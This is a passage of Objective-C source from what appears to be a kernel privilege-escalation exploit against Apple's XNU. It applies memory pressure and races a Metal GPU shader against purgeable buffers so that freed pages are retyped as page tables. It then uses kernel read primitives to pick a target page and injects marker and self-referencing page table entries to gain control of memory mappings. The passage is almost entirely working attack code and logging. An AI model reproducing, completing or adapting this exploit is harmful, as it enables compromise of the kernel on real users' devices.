                    @"BYPASS UPT MADV_DONTNEED buf=%d skipped=metal", b]);
                continue;
            }
            int rc = madvise(bufs[b].base, trackLen, MADV_DONTNEED);
            int er = errno;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT MADV_DONTNEED buf=%d rc=%d errno=%d",
                b, rc, er]);
            if (rc == 0) ++madvFree;
        }
        int iopl = 0, kw = 0, compS = 0, freeS = 0, active = 0, inactive = 0;
        int pageout = 0, other = 0, sb = -1, sp = -1, sqs = -1;
        uint64_t spa = 0;
        UPTSampleTrackedState(&env, "MADVD", -1, 16, &iopl, &kw, &compS,
                              &freeS, &active, &inactive, &pageout, &other,
                              &sb, &sp, &sqs, &spa);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SAMPLE tag=MADVD madvOk=%d iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d sampleBuf=%d samplePage=%d qs=%d pa=0x%llx",
            madvFree, iopl, kw, compS, freeS, active, inactive, pageout,
            other, sb, sp, sqs, spa]);
        if (freeS > 0 || pageout > 0 || compS > 0) {
            pressureDone = YES;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT MADV_TRIGGER freeQ=%d comp=%d pageout=%d",
                freeS, compS, pageout]);
        }
    }

    // Alternate small CPU pressure bursts (no shader running) with short
    // leaf-table churn bursts (shader racing). As soon as the tracked-page
    // sample shows any page free / compressed / pageout, stop allocating CPU
    // chunks immediately and switch to churn so freed tracked pages are taken
    // as page tables (retyped XNU_DEFAULT -> XNU_PAGE_TABLE) instead of being
    // swallowed as chunk data.
    BOOL abortAll = NO;
    int pressureIter = 0;
    int churnCycles = 0;
    const int maxLeafCycles = 400;
    BOOL useConc = YES;
    if (useConc) {
        // Metal purgeable race: launch a long GPU shader, mark the tracked
        // buffers volatile while it is executing, and fault leaf tables while
        // the GPU still holds the mapping.
        if (!env.userProof && !env.pteInjected && sprayReady &&
            env.markerValid && env.sprayPSO && NowNs() < experimentDeadlineNs) {
            BypassLog(@"BYPASS UPT FREEINJ_BEGIN");
            if (env.sprayHits) {
                memset(env.sprayHits.contents, 0,
                       (size_t)env.nbuf * UPT_NPAGES * sizeof(uint32_t));
            }
            memset(env.sprayDataWords.contents, 0,
                   (size_t)env.nbuf * UPT_NPAGES * sizeof(uint64_t));
            __sync_synchronize();
            gUPTNoRetainRefs = 0;
            // Pre-fault block 0 so the 64GB-window intermediate L1 table and
            // block 0's leaf table already exist. Pre-map block 1 without
            // writing so the post-injection fault needs only one allocation:
            // the block 1 leaf page table.
            uint64_t preVA = 0, faultVA = 0;
            BOOL prepOk = UPTMapSharedChurnBlock(&env, 0, YES, &preVA) &&
                          UPTMapSharedChurnBlock(&env, 1, NO, &faultVA);
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_PREP ok=%d sharedFd=%d preVA=0x%llx faultVA=0x%llx",
                prepOk ? 1 : 0, env.sharedFd, preVA, faultVA]);
            // Refault and refresh recorded PAs: GPU-private pressure may have
            // evicted tracked pages, and stale PA metadata must never be used
            // as an injection target.
            int refreshMapped = 0, refreshCanary = 0, refreshWalkBad = 0;
            int refreshDeferred = 0;
            for (int b = 0; b < env.nbuf; ++b) {
                UPTBuf *bb = &env.bufs[b];
                for (int k = 0; k < UPT_NPAGES; ++k) {
                    if (!bb->havePT[k] || !bb->base) continue;
                    uint64_t uva = (uint64_t)(bb->base +
                        (size_t)k * (size_t)env.pageSize);
                    volatile uint64_t touched =
                        *(volatile uint64_t *)(uintptr_t)uva;
                    (void)touched;
                    ++refreshMapped;
                    ++refreshDeferred;
                }
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_REFRESH mapped=%d canaryOk=%d walkBad=%d deferred=%d",
                refreshMapped, refreshCanary, refreshWalkBad,
                refreshDeferred]);

            // Resolve the injecting thread and start the parked helper BEFORE
            // starting the GPU keeper: both walk the kernel thread list via
            // KRW and can take long enough to trip the GPU command-buffer
            // hang watchdog if a shader is already running.
            uint64_t mainThread = 0, packedScan = 0, cpudScan = 0;
            BOOL mainOk = UPTFindCurrentThread(&mainThread, &packedScan,
                                               &cpudScan);
            UPTFaultWorkerHandle wh;
            memset(&wh, 0, sizeof(wh));
            BOOL workerOk = prepOk && mainOk && mainThread &&
                UPTStartFaultWorker(faultVA, &wh);
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_WORKER ok=%d thread=0x%llx cpu=0x%llx",
                workerOk ? 1 : 0, mainThread, packedScan]);

            // Validate and freeze a fixed target candidate BEFORE committing
            // the GPU keeper.  Once the keeper is running, every read must be
            // kept to an absolute minimum so the command buffer finishes its
            // work before the IOGPU hang watchdog (about 500ms).
            //
            // The initial per-buffer walk already recorded every tracked PA.
            // We sort candidates by their implied vm_page metadata address in
            // userspace and only walk/validate the top handful.  Walking all
            // 256 pages through the ANE carrier costs hundreds of megabytes of
            // temporary disk/ANE cache and is unnecessary: ~87% of the pages
            // are idle object pages, so the highest-address candidates almost
            // always qualify.
            int tb = -1, tk = -1;
            uint64_t preCandidateMetaVA = 0;
            uint64_t bestCandidateMetaVA = 0;
            int candPages = 0, candWalkFail = 0, candCanaryFail = 0;
            int candMetaFail = 0, candReadFail = 0;
            int candQ01Fail = 0, candQ01NonZero = 0;
            int candCanonFail = 0, candSwqsFail = 0;
            int candIdleFail = 0, candObjFail = 0;
            int candSel = 0;
            int firstB = -1, firstK = -1, zeroB = -1, zeroK = -1;
            int lastB = -1, lastK = -1;
            uint64_t firstSnap[8] = {0}, zeroSnap[8] = {0}, lastSnap[8] = {0};
            if (prepOk && mainOk && mainThread && workerOk) {
                BOOL tested[UPT_NBUF * UPT_NPAGES];
                memset(tested, 0, sizeof(tested));
                int candTries = 0;
                for (int pass = 0; pass < 20 && candSel < 12; ++pass) {
                    int pb = -1, pk = -1;
                    uint64_t pmeta = 0;
                    for (int b = 0; b < env.nbuf; ++b) {
                        UPTBuf *bb = &env.bufs[b];
                        for (int k = 0; k < UPT_NPAGES; ++k) {
                            if (!bb->havePT[k] || !bb->managed[k] ||
                                !bb->base || !bb->pa[k]) continue;
                            int ti = b * UPT_NPAGES + k;
                            if (tested[ti]) continue;
                            uint32_t pn = (uint32_t)(bb->pa[k] >> 14);
                            if (pn < gVM.firstPnum ||
                                (uint64_t)(pn - gVM.firstPnum) >=
                                    (uint64_t)gVM.count) continue;
                            uint64_t mv = gVM.pagesPtr +
                                (uint64_t)(pn - gVM.firstPnum) * 0x40ULL;
                            if (!UPTMetaPtrOk(mv)) continue;
                            if (mv > pmeta) {
                                pmeta = mv;
                                pb = b;
                                pk = k;
                            }
                        }
                    }
                    if (pb < 0 || pk < 0) break;
                    tested[pb * UPT_NPAGES + pk] = YES;
                    ++candTries;
                    ++candPages;
                    UPTBuf *bb = &env.bufs[pb];
                    uint64_t uva = (uint64_t)(bb->base +
                        (size_t)pk * (size_t)env.pageSize);
                    volatile uint64_t touched =
                        *(volatile uint64_t *)(uintptr_t)uva;
                    (void)touched;
                    BypassPteWalk w = WalkUserVA(uva);
                    if (!w.ok || !UPTManagedPA(w.pa)) {
                        ++candWalkFail;
                        continue;
                    }
                    bb->pa[pk] = w.pa;
                    bb->alias[pk] = w.alias;
                    uint64_t check = 0;
                    if (!KReadU64(w.alias, &check) ||
                        check != bb->canary[pk]) {
                        ++candCanaryFail;
                        continue;
                    }
                    uint32_t pnum = (uint32_t)(w.pa >> 14);
                    if (pnum < gVM.firstPnum ||
                        (uint64_t)(pnum - gVM.firstPnum) >=
                            (uint64_t)gVM.count) {
                        ++candMetaFail;
                        continue;
                    }
                    uint64_t metaVA = gVM.pagesPtr +
                        (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL;
                    if (!UPTMetaPtrOk(metaVA)) {
                        ++candMetaFail;
                        continue;
                    }
                    uint64_t snap[8] = {0};
                    if (!KReadBytes(metaVA, snap, sizeof(snap))) {
                        ++candReadFail;
                        continue;
                    }
                    if (firstB < 0) {
                        firstB = pb; firstK = pk;
                        memcpy(firstSnap, snap, sizeof(snap));
                    }
                    lastB = pb; lastK = pk;
                    memcpy(lastSnap, snap, sizeof(snap));
                    if (snap[0] == 0 && snap[1] == 0 && zeroB < 0) {
                        zeroB = pb; zeroK = pk;
                        memcpy(zeroSnap, snap, sizeof(snap));
                    }
                    if (snap[0] != 0 || snap[1] != 0) {
                        ++candQ01NonZero;
                    }
                    if ((snap[5] & 0x00800000ULL) == 0) {
                        ++candCanonFail;
                        continue;
                    }
                    uint16_t sw = (uint16_t)(snap[5] & 0xffffULL);
                    uint8_t sqs = (uint8_t)((snap[5] >> 16) & 0x0fULL);
                    if (gUPTIdleGpuInject) {
                        uint8_t ssp = (uint8_t)((snap[5] >> 20) & 0x03ULL);
                        BOOL idlePage = (sw == 0 &&
                            (sqs == 10 || sqs == 11 || sqs == 12) &&
                            snap[1] == 0 && ssp == 0);
                        BOOL objPage = (snap[3] >> 32) != 0 &&
                            snap[4] != ~0ULL && snap[2] != 0;
                        if (!idlePage) {
                            ++candIdleFail;
                            continue;
                        }
                        if (!objPage) {
                            ++candObjFail;
                            continue;
                        }
                    } else if (sw == 0 &&
                        (sqs == 2 || sqs == 3 || sqs == 4 || sqs == 7)) {
                        ++candSwqsFail;
                        continue;
                    }
                    ++candSel;
                    if (metaVA > bestCandidateMetaVA) {
                        bestCandidateMetaVA = metaVA;
                        tb = pb;
                        tk = pk;
                        preCandidateMetaVA = metaVA;
                    }
                }
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_CANDIDATE ok=%d buf=%d page=%d pa=0x%llx meta=0x%llx",
                tb >= 0 ? 1 : 0, tb, tk,
                (tb >= 0) ? env.bufs[tb].pa[tk] : 0, preCandidateMetaVA]);
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_CANDIDATE_SCAN pages=%d walkFail=%d canaryFail=%d metaFail=%d readFail=%d q01Fail=%d q01NZ=%d canonFail=%d swqsFail=%d idleFail=%d objFail=%d sel=%d first=%d/%d:%llx,%llx,%llx,%llx,%llx,%llx zero=%d/%d:%llx,%llx,%llx,%llx,%llx,%llx last=%d/%d:%llx,%llx,%llx,%llx,%llx,%llx",
                candPages, candWalkFail, candCanaryFail, candMetaFail,
                candReadFail, candQ01Fail, candQ01NonZero, candCanonFail, candSwqsFail,
                candIdleFail, candObjFail,
                candSel, firstB, firstK,
                firstSnap[0], firstSnap[1], firstSnap[2], firstSnap[3],
                firstSnap[4], firstSnap[5],
                zeroB, zeroK,
                zeroSnap[0], zeroSnap[1], zeroSnap[2], zeroSnap[3],
                zeroSnap[4], zeroSnap[5],
                lastB, lastK,
                lastSnap[0], lastSnap[1], lastSnap[2], lastSnap[3],
                lastSnap[4], lastSnap[5]]);

            // Keep a long-running shader on all tracked buffers so IOGPU
            // holds their UPL/GPU wiring while the helper faults.  The target
            // thread is switched into PTE-spray mode later by updating the
            // shared params buffer.
            uint64_t keeperStart = 0;
            gUPTSprayTargetOnly = 0;
            gUPTSprayTargetIndex = 0;
            gUPTSprayTargetBuf = 0;
            gUPTSprayGo = 1;
            gUPTSpraySelfPA = 0;
            __sync_synchronize();
            BOOL idleInject = (gUPTIdleGpuInject != 0);
            id<MTLCommandBuffer> keeperCB =
                (!idleInject && workerOk && tb >= 0)
                    ? UPTCommitSpray(&env, 1000000U, 0U, &keeperStart)
                    : nil;
            uint64_t keeperReady = 0;
            int keeperIopl = 0, keeperTries = 0;
            if (!idleInject && keeperCB && preCandidateMetaVA) {
                volatile UPTSprayParams *ksp =
                    (volatile UPTSprayParams *)env.sprayParams.contents;
                // Give the GPU a brief moment to start; then poll only the
                // target page's vm_page state word.
                usleep(3000);
                for (int tries = 0; tries < 30; ++tries) {
                    keeperTries = tries + 1;
                    uint64_t q5 = 0;
                    if (KReadU64(preCandidateMetaVA + 0x28ULL, &q5)) {
                        uint16_t wire = (uint16_t)(q5 & 0xffffULL);
                        uint8_t qs = (uint8_t)((q5 >> 16) & 0x0fULL);
                        if (wire > 0 && qs == 14) {
                            keeperIopl = 1;
                            break;
                        }
                    }
                    if (keeperCB.status == MTLCommandBufferStatusError ||
                        keeperCB.status >= MTLCommandBufferStatusCompleted) {
                        break;
                    }
                    usleep(1000);
                }
                // Do not depend on live GPU->CPU writes from the running
                // command buffer.  The GPU has wired the target page as soon
                // as it enters the scheduled/executing state; the shader's
                // normal multi-page loop will later notice when this page is
                // retyped as a leaf page table and write the marker PTE.
                keeperReady = ksp->ready;
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_KEEPER cb=%d idle=%d ready=0x%llx iopl=%d tries=%d status=%ld",
                keeperCB ? 1 : 0, idleInject ? 1 : 0, keeperReady,
                keeperIopl, keeperTries, (long)keeperCB.status]);
            BOOL targetScanOk =
                (tb >= 0 && tk >= 0 && (idleInject || keeperIopl != 0));
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_TARGET_SELECT ok=%d buf=%d page=%d pa=0x%llx",
                targetScanOk ? 1 : 0, tb, tk,
                (tb >= 0 && tk >= 0) ? env.bufs[tb].pa[tk] : 0]);
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_KEEPER_STAGE stage=select status=%ld elapsed_us=%llu",
                (long)keeperCB.status,
                (unsigned long long)((NowNs() - keeperStart) / 1000ULL)]);
            uint64_t pinMetaVA = 0;
            uint64_t injBefore[8] = {0}, injDesired[8] = {0};
            BOOL targetPrepOk = NO;
            if (targetScanOk && mainOk && mainThread) {
                targetPrepOk = UPTPrepareInjectTargetFast(&env, tb, tk,
                    &pinMetaVA, injBefore, injDesired);
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_KEEPER_STAGE stage=prep status=%ld elapsed_us=%llu",
                (long)keeperCB.status,
                (unsigned long long)((NowNs() - keeperStart) / 1000ULL)]);
            uint64_t raceStart = NowNs();
            BOOL keeperTargetOk = NO;
            id<MTLCommandBuffer> longCB = keeperCB;
            if (idleInject) {
                keeperTargetOk = prepOk && targetScanOk && targetPrepOk &&
                    workerOk;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT FREEINJ_KEEPER_TARGET idle=1 ok=%d buf=%d page=%d selfPA=0x%llx status=0",
                    keeperTargetOk ? 1 : 0, tb, tk,
                    (tb >= 0) ? env.bufs[tb].pa[tk] : 0]);
            } else if (keeperCB && prepOk && targetScanOk && targetPrepOk &&
                workerOk && env.sprayParams &&
                longCB.status < MTLCommandBufferStatusCompleted &&
                longCB.status != MTLCommandBufferStatusError) {
                volatile UPTSprayParams *sp =
                    (volatile UPTSprayParams *)env.sprayParams.contents;
                sp->targetBuf = (uint32_t)tb;
                sp->targetIndex = (uint32_t)tk;
                sp->selfPA = env.bufs[tb].pa[tk];
                sp->go = 1;
                sp->stop = 0;
                __sync_synchronize();
                // Leave targetOnly=0: all 256 shader threads loop over the
                // tracked pages.  The target thread will observe the page
                // after it is retyped into a leaf page table, write the
                // marker PTE at entry 2047, set its hit, and exit.
                volatile uint32_t *hits =
                    (volatile uint32_t *)env.sprayHits.contents;
                NSUInteger hidx = (NSUInteger)tb * UPT_NPAGES +
                    (NSUInteger)tk;
                keeperTargetOk = YES;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT FREEINJ_KEEPER_TARGET ok=%d hits=%u buf=%d page=%d selfPA=0x%llx wait_us=0 status=%ld",
                    keeperTargetOk ? 1 : 0, hits[hidx], tb, tk,
                    env.bufs[tb].pa[tk], (long)longCB.status]);
            }
            gUPTWaitEvent = nil;
            if (!keeperTargetOk || !prepOk || !targetPrepOk || !workerOk) {
                if (longCB && env.sprayParams) {
                    UPTSprayParams *sp =
                        (UPTSprayParams *)env.sprayParams.contents;
                    sp->stop = 1;
                    __sync_synchronize();
                    uint64_t stopStart = NowNs();
                    while (longCB.status < MTLCommandBufferStatusCompleted &&
                           longCB.status != MTLCommandBufferStatusError &&
                           (NowNs() - stopStart) < 600000000ULL) {
                        usleep(500);
                    }
                    if (longCB.status >= MTLCommandBufferStatusCompleted ||
                        longCB.status == MTLCommandBufferStatusError) {
                        [longCB waitUntilCompleted];
                    }
                }
                if (wh.started) UPTStopFaultWorker(&wh);
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT FREEINJ_COMMIT_FAIL cb=%d keeper=%d prep=%d target=%d worker=%d",
                    longCB ? 1 : 0, keeperTargetOk ? 1 : 0,
                    prepOk ? 1 : 0, targetPrepOk ? 1 : 0,
                    workerOk ? 1 : 0]);
                abortAll = YES;
            } else {
                uint64_t schedStart = NowNs();
                if (idleInject) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GATE_COMMITTED wait_us=0 status=0 idle=1 err=(none)"]);
                } else {
                    while (longCB.status < MTLCommandBufferStatusScheduled &&
                           longCB.status != MTLCommandBufferStatusError &&
                           (NowNs() - schedStart) < 500000000ULL) {
                        usleep(1000);
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GATE_COMMITTED wait_us=%llu status=%ld err=%@",
                        (unsigned long long)((NowNs() - raceStart) / 1000ULL),
                        (long)longCB.status,
                        longCB.error.localizedDescription ?: @"(none)"]);
                }
                uint64_t freeHeadAddr = 0;
                BOOL inj = NO;
                uint64_t injStartNs = NowNs();
                if (!idleInject &&
                    longCB.status == MTLCommandBufferStatusError) {
                    BypassLog(@"BYPASS UPT GATE_ERROR aborting");
                    UPTStopFaultWorker(&wh);
                    abortAll = YES;
                } else {
                    inj = UPTInjectPreparedWorker(&env, tb, tk, faultVA,
                        mainThread, &wh, pinMetaVA, injBefore, injDesired,
                        NULL, &freeHeadAddr);
                }
                BOOL qMoved = inj;
                BOOL targetReady = NO;
                int faults = 0;
                uint64_t readyVA = 0, readyL1E = 0, readyLeaf0 = 0;
                uint64_t activeStartNs = NowNs();
                if (inj) {
                    // The parked helper already faulted block 1 (or its
                    // first page) immediately after publication.  Block 0
                    // was prefaulted before the shader started.
                    env.churnFaultedBlocks = 2;
                    faults = 1;
                    uint64_t faultDoneNs = gUPTInjFaultDoneNs;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT FREEINJ_INJECT inj=1 meta=0x%llx freeHeadAddr=0x%llx workerCpu=%u mainCpu=%u slot0B=0x%llx headB=0x%llx warm_ms=%llu meta_us=%llu check_us=%llu arm_us=%llu rt_kr=%d rt_comp=%llu publish_us=%llu fault_us=%llu total_ms=%llu status=%ld",
                        pinMetaVA, freeHeadAddr,
                        gUPTInjBWorkerCpu, gUPTInjBMainCpu,
                        gUPTInjBSlot0Before, gUPTInjBHeadBefore,
                        (unsigned long long)((gUPTInjWarmDoneNs - gUPTInjWarmStartNs) / 1000000ULL),
                        (unsigned long long)((gUPTInjReadDoneNs - gUPTInjCritStartNs) / 1000ULL),
                        (unsigned long long)((gUPTInjFinalCheckNs - gUPTInjReadDoneNs) / 1000ULL),
                        (unsigned long long)gUPTInjArmUs,
                        gUPTInjRtKr,
                        (unsigned long long)gUPTInjRtComp,
                        (unsigned long long)((gUPTInjPublishDoneNs - gUPTInjFinalCheckNs) / 1000ULL),
                        (unsigned long long)((faultDoneNs - gUPTInjPublishDoneNs) / 1000ULL),
                        (unsigned long long)((faultDoneNs - gUPTInjPrepStartNs) / 1000000ULL),
                        (long)longCB.status]);
                    uint64_t a0 = 0, st = 0;
                    KReadU64(pinMetaVA + 0x28ULL, &st);
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT FREEINJ_TARGET_META meta=0x%llx qs=%d wire=%d state=0x%llx",
                        pinMetaVA, (int)((st >> 16) & 0x0fULL),
                        (int)(st & 0xffffULL), st]);
                    KReadU64(env.bufs[tb].alias[tk], &a0);
                    uint64_t postSlot0 = 0, postHead = 0;
                    if (gUPTInjX9Addr) {
                        KReadU64(gUPTInjX9Addr, &postSlot0);
                        KReadU64(gUPTInjX9Addr + 8ULL, &postHead);
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT FREEINJ_FAULT buf=%d page=%d faultVA=0x%llx entry0=0x%llx qs=%d wire=%d state=0x%llx slot0=0x%llx head=0x%llx elapsed_us=%llu status=%ld",
                        tb, tk, faultVA, a0,
                        (int)((st >> 16) & 0x0fULL),
                        (int)(st & 0xffffULL), st, postSlot0, postHead,
                        (unsigned long long)((NowNs() - activeStartNs) / 1000ULL),
                        (long)longCB.status]);
                    if (UPTFastFindLeaf(&env, env.bufs[tb].pa[tk],
                                        env.bufs[tb].alias[tk], &readyVA,
                                        &readyL1E, &readyLeaf0)) {
                        targetReady = YES;
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT TARGET_READY cyc=0 buf=%d page=%d pa=0x%llx va=0x%llx l1e=0x%llx entry0=0x%llx elapsed_us=%llu status=%ld",
                            tb, tk, env.bufs[tb].pa[tk], readyVA, readyL1E,
                            readyLeaf0,
                            (unsigned long long)((NowNs() - activeStartNs) / 1000ULL),
                            (long)longCB.status]);
                    } else {
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT TARGET_STATE cyc=0 qs=%d wire=%d state=0x%llx a0=0x%llx fault_us=0 elapsed_us=%llu",
                            (int)((st >> 16) & 0x0fULL),
                            (int)(st & 0xffffULL), st, a0,
                            (unsigned long long)((NowNs() - activeStartNs) / 1000ULL)]);
                    }
                }
                if (targetReady && idleInject) {
                    uint64_t allocMeta[8] = {0};
                    BOOL metaOk = KReadBytes(pinMetaVA, allocMeta,
                                             sizeof(allocMeta));
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT FREEINJ_LEAF_META ok=%d meta=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx qs=%d wire=%d",
                        metaOk ? 1 : 0, pinMetaVA, allocMeta[0],
                        allocMeta[1], allocMeta[2], allocMeta[3],
                        allocMeta[4], allocMeta[5],
                        (int)((allocMeta[5] >> 16) & 0x0fULL),
                        (int)(allocMeta[5] & 0xffffULL)]);
                    if (metaOk) {
                        BOOL proof = UPTIdleGpuLeafWrite(&env, tb, tk,
                            pinMetaVA, allocMeta, injBefore, readyVA,
                            readyLeaf0);
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT FREEINJ_IDLE_RESULT proof=%d injected=%d",
                            proof ? 1 : 0,
                            env.pteInjected ? 1 : 0]);
                    }
                } else if (targetReady) {
                    // In target-only mode the shader is already running and
                    // continuously writing marker/self PTEs at entries
                    // 2047/2046 across the bzero/retype window.  Poll the
                    // leaf alias for the marker while the GPU is still
                    // active, then stop the shader before verifying.
                    uint64_t markStart = NowNs();
                    uint64_t e0after = 0, e46after = 0, e47after = 0;
                    BOOL markerSeen = NO;
                    for (int tries = 0; tries < 1500; ++tries) {
                        e47after = 0;
                        KReadU64(env.bufs[tb].alias[tk] +
                                 2047ULL * 8ULL, &e47after);
                        if (UPTIsMarkerPTE(&env, e47after)) {
                            markerSeen = YES;
                            break;
                        }
                        if (longCB.status == MTLCommandBufferStatusError) break;
                        usleep(200);
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GPU_MARKER_WAIT seen=%d wait_us=%llu entry2047=0x%llx status=%ld",
                        markerSeen ? 1 : 0,
                        (unsigned long long)((NowNs() - markStart) / 1000ULL),
                        e47after, (long)longCB.status]);
                    if (env.sprayParams) {
                        UPTSprayParams *sp = (UPTSprayParams *)env.sprayParams.contents;
                        sp->stop = 1;
                        __sync_synchronize();
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GATE_SIGNAL qMoved=%d elapsed_us=%llu status=%ld",
                        qMoved ? 1 : 0,
                        (unsigned long long)((NowNs() - raceStart) / 1000ULL),
                        (long)longCB.status]);
                    uint64_t sigStart = NowNs();
                    while (longCB.status < MTLCommandBufferStatusCompleted &&
                           longCB.status != MTLCommandBufferStatusError &&
                           (NowNs() - sigStart) < 1500000000ULL) {
                        usleep(500);
                    }
                    if (longCB.status >= MTLCommandBufferStatusCompleted ||
                        longCB.status == MTLCommandBufferStatusError) {
                        [longCB waitUntilCompleted];
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GATE_CB_DONE status=%ld err=%@ sig_elapsed_us=%llu",
                        (long)longCB.status,
                        longCB.error.localizedDescription ?: @"(none)",
                        (unsigned long long)((NowNs() - sigStart) / 1000ULL)]);
                    KReadU64(env.bufs[tb].alias[tk], &e0after);
                    KReadU64(env.bufs[tb].alias[tk] + 2046ULL * 8ULL,
                             &e46after);
                    KReadU64(env.bufs[tb].alias[tk] + 2047ULL * 8ULL,
                             &e47after);
                    BOOL selfPTEOk = (e46after & 3ULL) == 3ULL &&
                        (e46after & kUPTPAMask) ==
                        (env.bufs[tb].pa[tk] & kUPTPAMask);
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT LEAF_AFTER_GPU entry0=0x%llx entry2046=0x%llx entry2047=0x%llx marker=%d selfPTE=%d",
                        e0after, e46after, e47after,
                        UPTIsMarkerPTE(&env, e47after) ? 1 : 0,
                        selfPTEOk ? 1 : 0]);
                    int hb2 = -1, hk2 = -1;
                    BOOL hit2 = UPTProcessHits(&env, &hb2, &hk2);
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT PURGE_SPRAY faults=%d postFaults=0 gpu_ms=%llu hit=%d hb=%d hk=%d",
                        faults,
                        (unsigned long long)((NowNs() - raceStart) / 1000000ULL),
                        hit2 ? 1 : 0, hb2, hk2]);
                    if (hit2) {
                        if (UPTHandleHit(&env, hb2, hk2)) {
                            BypassLog(@"BYPASS UPT PURGE_HIT_VERIFIED");
                        } else {
                            BypassLog(@"BYPASS UPT HIT_UNVERIFIED");
                        }
                    }
                    if (!env.userProof && UPTIsMarkerPTE(&env, e47after)) {
                        UPTVerifyInjectedPTE(&env, "RACE_DIRECT", tb, tk,
                                             readyVA, e47after);
                    }
                    if (selfPTEOk) {
                        uint64_t selfVA = readyVA + 2046ULL * env.pageSize;
                        env.pteInjected = YES;
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT SELF_PTE_READY va=0x%llx pte=0x%llx markerPA=0x%llx targetPA=0x%llx userProof=%d",
                            selfVA, e46after, env.markerPA,
                            env.bufs[tb].pa[tk],
                            env.userProof ? 1 : 0]);
                    }
                    BOOL lf2 = NO;
                    if (env.churnBase && env.churnSize &&
                        env.churnFaultedBlocks) {
                        uint64_t fs = env.churnFaultedBlocks * (32ULL << 20);
                        if (fs > env.churnSize) fs = env.churnSize;
                        lf2 = UPTCheckMappingLeafTables(&env, env.churnBase,
                                                        fs, "PURGE");
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT PURGE_LEAFCHECK found=%d injected=%d",
                        lf2 ? 1 : 0, env.pteInjected ? 1 : 0]);
                } else {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT TARGET_TIMEOUT faults=%d elapsed_us=%llu status=%ld",
                        faults,
                        (unsigned long long)((NowNs() - activeStartNs) / 1000ULL),
                        (long)longCB.status]);
                    // Never signal the shader if the target is not a verified leaf table.
                    // Set stop and leave the command pending for process teardown.
                    if (env.sprayParams) {
                        UPTSprayParams *sp = (UPTSprayParams *)env.sprayParams.contents;
                        sp->stop = 1;
                        __sync_synchronize();
                    }
                    uint64_t stopStart = NowNs();
                    while (longCB.status < MTLCommandBufferStatusCompleted &&
                           longCB.status != MTLCommandBufferStatusError &&
                           (NowNs() - stopStart) < 200000000ULL) {
                        usleep(1000);
                    }
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GATE_STOP status=%ld wait_ms=%llu err=%@",
                        (long)longCB.status,
                        (unsigned long long)((NowNs() - stopStart) / 1000000ULL),
                        longCB.error.localizedDescription ?: @"(none)"]);
                }
                int iopl2 = 0, kw2 = 0, compS2 = 0, freeS2 = 0, active2 = 0;
                int inactive2 = 0, pageout2 = 0, other2 = 0;
                int sb2 = -1, sp2 = -1, sqs2 = -1;
                uint64_t spa2 = 0;
                UPTSampleTrackedState(&env, "PURGEEND", 0, 16,
                                      &iopl2, &kw2, &compS2, &freeS2,
                                      &active2, &inactive2, &pageout2,
                                      &other2, &sb2, &sp2, &sqs2, &spa2);
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT SAMPLE tag=PURGEEND iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d",
                    iopl2, kw2, compS2, freeS2, active2, inactive2,
                    pageout2, other2]);
                if (churnRaw) {
                    munmap(churnRaw, churnMapSize);
                    churnRaw = NULL;
                }
                env.churnBase = 0;
                env.churnSize = 0;
                env.churnFaultedBlocks = 0;
            }
        }
    } else
    while (!env.userProof && !env.pteInjected && sprayReady && !abortAll &&
           env.markerValid && env.sprayPSO &&
           churnCycles < maxLeafCycles && NowNs() < experimentDeadlineNs) {
        BOOL pressureTriggered = NO;
        BOOL pressureSampled = NO;
        const char *why = "round_end";
        for (int pi = 0; pi < 500; ++pi) {
            if (NowNs() > experimentDeadlineNs) {
                abortAll = YES;
                break;
            }
            UPTVmStats(&freeCount, &comp);
            UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
            if ((freeCount > 0 && freeCount < 800) ||
                (msLevel >= 0 && msLevel <= 12)) {
                pressureTriggered = YES;
                why = "very_tight";
                break;
            }
            if (pressureDone) {
                pressureTriggered = YES;
                why = "pressure_done";
                break;
            }
            if (env.chunkCount >= 104) {
                pressureDone = YES;
                pressureTriggered = YES;
                why = "chunk_cap";
                break;
            }
            size_t pSize = (env.chunkCount < 200) ? (8ULL << 20)
                                                  : (4ULL << 20);
            uint8_t *chunk = UPTAllocAlignedChunk(pSize, step);
            if (!chunk) {
                pressureDone = YES;
                pressureTriggered = YES;
                why = "mmap_stop";
